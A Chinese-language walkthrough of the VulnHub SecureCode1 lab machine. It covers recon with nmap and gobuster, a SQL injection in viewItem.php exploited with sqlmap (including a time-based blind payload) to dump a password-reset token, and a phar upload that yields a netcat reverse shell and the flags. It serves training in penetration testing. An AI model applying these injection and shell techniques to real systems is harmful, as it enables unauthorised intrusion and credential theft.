---
date: 2025-01-27T22:09:49+08:00
title : 'VulnHub-SecureCode1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.1.46 -p 80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Coming Soon 2
| http-robots.txt: 1 disallowed entry
|_/login/*
MAC Address: 08:00:27:D5:D0:EA (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14
Network Distance: 1 hop

$ gobuster dir -u http://192.168.1.46/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt --random-agent --random-agent -x zip --timeout 60s
/login                (Status: 301) [Size: 312] [--> http://192.168.1.46/login/]
/profile              (Status: 301) [Size: 314] [--> http://192.168.1.46/profile/]
/users                (Status: 301) [Size: 312] [--> http://192.168.1.46/users/]
/item                 (Status: 301) [Size: 311] [--> http://192.168.1.46/item/]
/include              (Status: 301) [Size: 314] [--> http://192.168.1.46/include/]
/asset                (Status: 301) [Size: 312] [--> http://192.168.1.46/asset/]
/source_code.zip      (Status: 200) [Size: 5275298]
```

放到 phpstorm 里面看一下

在 viewitem.php 文件中找到了 sql 注入点

这个地方是由于没有 exit() 函数导致后续代码被执行

然后 id 直接拼接到 sql语句上了

```text
$ sqlmap -u http://192.168.1.46/item/viewItem.php?id=5
...
got a 302 redirect to 'http://192.168.1.46/login/login.php'. Do you want to follow? [Y/n] n
you have not declared cookie(s), while server wants to set its own ('PHPSESSID=eueiik8ecag...uo7oc7qq53'). Do you want to use those [Y/n]
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n]
for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n]
GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N]

sqlmap identified the following injection point(s) with a total of 74 HTTP(s) requests:
---
Parameter: id (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: id=5 AND (SELECT 7700 FROM (SELECT(SLEEP(5)))ftIT)
---
...

$ sqlmap -u http://192.168.1.46/item/viewItem.php?id=5 -dbs
available databases [5]:
[*] hackshop
[*] information_schema
[*] mysql
[*] performance_schema
[*] sys

$ sqlmap -u http://192.168.1.46/item/viewItem.php?id=5 -D hackshop --tables
Database: hackshop
[3 tables]
+-------+
| level |
| user  |
| item  |
+-------+

$ sqlmap -u http://192.168.1.46/item/viewItem.php?id=5 -D hackshop -T user --columns
Database: hackshop
Table: user
[7 columns]
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| email    | varchar(100) |
| gender   | varchar(10)  |
| id       | int(5)       |
| id_level | int(5)       |
| password | varchar(50)  |
| token    | varchar(50)  |
| username | varchar(50)  |
+----------+--------------+
```

这里可以看到如果重设密码会在 token 的数据库里面生成一个重设密码的链接

```text
$ sqlmap -u http://192.168.1.46/item/viewItem.php?id=5 -D hackshop -T user -C tok
en --dump
+-----------------+
| token           |
+-----------------+
| <blank>         |
| Yfr0TDadi7Zwjuq |
+-----------------+
```

访问: http://192.168.1.46/login/doResetPassword.php?token=Yfr0TDadi7Zwjuq

```text
Congrats, FLAG1: 0410e2bd77f66dc9a567ab00aa29599cd
```

没有禁止 phar

上传之前 nc 监听

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.46] 37044
Linux secure 4.15.0-20-generic #21-Ubuntu SMP Tue Apr 24 06:16:15 UTC 2018 x86_64 x86_64 x86_64 GNU/Linux
 10:47:43 up  2:17,  0 users,  load average: 0.00, 0.00, 0.09
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$

www-data@secure:/var/www$ cat flag2.txt
legendary

FLAG2: 3599f5effdb3ed07d9a90a4ed19d13ad4
```

本机器只有两个 flag
